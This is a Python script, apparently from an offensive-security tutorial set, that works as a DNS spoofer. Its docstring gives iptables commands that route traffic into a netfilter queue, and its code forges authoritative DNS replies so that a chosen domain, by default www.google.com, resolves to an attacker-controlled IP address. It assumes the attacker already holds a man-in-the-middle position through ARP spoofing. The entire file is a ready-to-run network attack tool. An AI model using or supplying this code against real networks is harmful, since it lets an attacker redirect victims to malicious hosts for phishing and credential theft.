#!/usr/bin/env python3
"""
DNS Spoofer
===========
Intercepts DNS queries using Netfilterqueue and injects forged responses,
redirecting the target to an attacker-controlled IP address.

Must be used AFTER establishing a MITM position (ARP spoofing).

Usage:
    # First set up iptables to forward DNS to queue:
    iptables -I FORWARD -j NFQUEUE --queue-num 0
    # If testing locally:
    iptables -I OUTPUT -j NFQUEUE --queue-num 0

    python dns_spoofer.py

Requirements:
    pip install scapy netfilterqueue
    sudo apt install libnetfilter-queue-dev
    Must be run as root (sudo) on Linux
"""

import netfilterqueue
import scapy.all as scapy
import argparse


def get_arguments():
    parser = argparse.ArgumentParser(description="DNS Spoofer")
    parser.add_argument("-d", "--domain", dest="domain",
                        default="www.google.com",
                        help="Domain to spoof (e.g. www.example.com)")
    parser.add_argument("-r", "--redirect", dest="redirect_ip",
                        default="192.168.1.100",
                        help="IP address to redirect the domain to")
    return parser.parse_args()


# Globals set from arguments
TARGET_DOMAIN = ""
REDIRECT_IP   = ""


def process_packet(packet):
    """
    Called for every packet in the queue.
    If it's a DNS query matching our target domain,
    forge a DNS reply pointing to our redirect IP.
    """
    # Convert raw queue packet to Scapy packet
    scapy_packet = scapy.IP(packet.get_payload())

    # Check if this is a DNS query (DNSQR = DNS Question Record)
    if scapy_packet.haslayer(scapy.DNSQR):
        queried_domain = scapy_packet[scapy.DNSQR].qname.decode(errors="ignore")

        # Match target domain
        if TARGET_DOMAIN in queried_domain:
            print(f"[*] DNS query detected: {queried_domain}")
            print(f"[*] Spoofing → {REDIRECT_IP}")

            # Build forged DNS answer
            dns_response = scapy.DNSRR(
                rrname=scapy_packet[scapy.DNSQR].qname,
                rdata=REDIRECT_IP
            )

            # Modify the packet: replace the DNS layer
            scapy_packet[scapy.DNS].an   = dns_response   # answer section
            scapy_packet[scapy.DNS].ancount = 1            # 1 answer
            scapy_packet[scapy.DNS].qr   = 1               # this is a reply
            scapy_packet[scapy.DNS].aa   = 1               # authoritative

            # Remove checksums so Scapy recalculates correctly
            del scapy_packet[scapy.IP].len
            del scapy_packet[scapy.IP].chksum
            del scapy_packet[scapy.UDP].len
            del scapy_packet[scapy.UDP].chksum

            # Push modified packet back into the queue
            packet.set_payload(bytes(scapy_packet))
            print(f"[+] Spoofed DNS reply sent for {queried_domain}\n")

    # Accept the packet (modified or not)
    packet.accept()


def main():
    global TARGET_DOMAIN, REDIRECT_IP
    args = get_arguments()
    TARGET_DOMAIN = args.domain
    REDIRECT_IP   = args.redirect_ip

    print(f"[*] DNS Spoofer started")
    print(f"    Target domain: {TARGET_DOMAIN}")
    print(f"    Redirect to:   {REDIRECT_IP}")
    print("[*] Waiting for DNS queries... (CTRL+C to stop)\n")

    # Bind to Netfilter queue 0
    queue = netfilterqueue.NetfilterQueue()
    queue.bind(0, process_packet)

    try:
        queue.run()
    except KeyboardInterrupt:
        print("\n[!] Stopped. Don't forget to flush iptables rules:")
        print("    iptables --flush")


if __name__ == "__main__":
    main()
